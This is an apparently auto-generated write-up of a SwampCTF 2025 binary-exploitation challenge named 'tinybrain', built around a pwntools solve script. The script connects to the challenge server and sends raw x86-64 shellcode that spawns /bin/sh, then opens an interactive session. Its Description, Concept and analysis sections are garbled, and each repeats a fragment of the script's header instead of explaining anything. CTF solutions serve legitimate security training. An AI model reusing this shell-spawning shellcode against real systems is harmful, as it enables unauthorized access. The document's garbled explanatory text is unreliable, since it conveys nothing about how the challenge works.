# tinybrain

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9A7172A8A3E1E26E`
> Repository: ufsit/SwampCTF-2025-Challenges
> Original path: pwn/tinybrain/solve.py
> Source: https://github.com/ufsit/SwampCTF-2025-Challenges/blob/c279baf433ddc9ebf417d5e086603aceba5b19b7/pwn/tinybrain/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** SwampCTF 2025 Challenges
**Difficulty:** 

## Description

!/usr/bin/env python3 io = process("wrapper")

## Concept

!/usr/bin/env python3 io = process("wrapper")

## Objective

Use the documented tinybrain script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- tinybrain
- binary_exploitation
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python3 io = process("wrapper")

**Expected:** The script's inputs and assumptions match the target.

### exploitation: tinybrain

Run the documented tinybrain script with challenge-specific values.

```python
#!/usr/bin/env python3

from pwn import *

io = connect("chals.swampctf.com", 41414, level="debug")
#io = process("wrapper")

io.recvuntil(b":\n")
io.send(b"")

io.send(b"[q")

io.sendline(
    b"\x31\xc0\x48\xbb\xd1\x9d\x96\x91\xd0\x8c\x97\xff\x48\xf7\xdb\x53\x54\x5f\x99\x52\x57\x54\x5e\xb0\x3b\x0f\x05"
)

io.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `ufsit/SwampCTF-2025-Challenges`
- Path: `pwn/tinybrain/solve.py`
- Commit: `c279baf433ddc9ebf417d5e086603aceba5b19b7`
- URL: https://github.com/ufsit/SwampCTF-2025-Challenges/blob/c279baf433ddc9ebf417d5e086603aceba5b19b7/pwn/tinybrain/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
